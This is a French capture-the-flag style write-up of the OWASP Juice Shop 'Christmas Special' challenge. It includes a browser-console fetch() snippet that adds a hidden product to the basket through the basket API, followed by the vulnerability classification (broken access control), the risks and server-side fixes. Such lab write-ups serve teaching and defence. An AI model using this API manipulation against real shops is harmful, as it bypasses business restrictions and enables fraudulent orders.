# Christmas Special

## 1) Méthodologie :

### Etapes suivies :

1- Grâce au challenge "User Credentials", on a pu exfiltrer le schéma de la base de données et identifier que l'item "Christmas Special" correspond au ProductId 10.

2- Cet item n'est pas visible dans le catalogue du site, il est donc impossible de l'ajouter au panier via l'interface classique.

3- On ouvre la console du navigateur (F12) et on exécute le script suivant pour ajouter directement l'item dans le panier via l'API :
```javascript
fetch('/api/BasketItems/', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Authorization': 'Bearer ' + localStorage.getItem('token')
  },
  body: JSON.stringify({
    ProductId: 10,
    BasketId: 1,
    quantity: 1
  })
}).then(r => r.json()).then(console.log)
```

Le script fonctionne de la manière suivante :
- On envoie une requête POST directement à l'endpoint `/api/BasketItems/`
- Le header `Authorization` récupère le token JWT stocké dans le localStorage pour s'authentifier
- Le body contient le `ProductId: 10` (Christmas Special), le `BasketId: 1` (notre panier) et une `quantity: 1`

4- L'item Christmas Special est maintenant dans notre panier. On passe commande normalement.

![Christmas product](images/Christmas_special.png)

5- Cela va ensuite nous afficher le challenge réussi dans la page du Juice Shop

### Tools used :

- Console du navigateur, API REST

## 2) Vulnerabilities :

### Name :

- Broken Access Control (CWE-284)

### Composants affectés :

- Endpoint de l'API panier (/api/BasketItems/)

- Absence de vérification sur les produits ajoutables au panier

### Criticité :

- Élevée

## 3) Risques :

Cette vulnérabilité permet à un attaquant d'ajouter des produits cachés ou désactivés dans son panier en interagissant directement avec l'API

Les impacts possibles incluent :

- Achat de produits non disponibles ou retirés du catalogue

- Contournement des restrictions métier sur les produits

- Manipulation du panier via des appels API directs

## 4) Actions :

- Vérifier côté serveur que le produit est actif et disponible avant de l'ajouter au panier

- Ne pas se fier uniquement à l'interface pour restreindre les actions utilisateurs
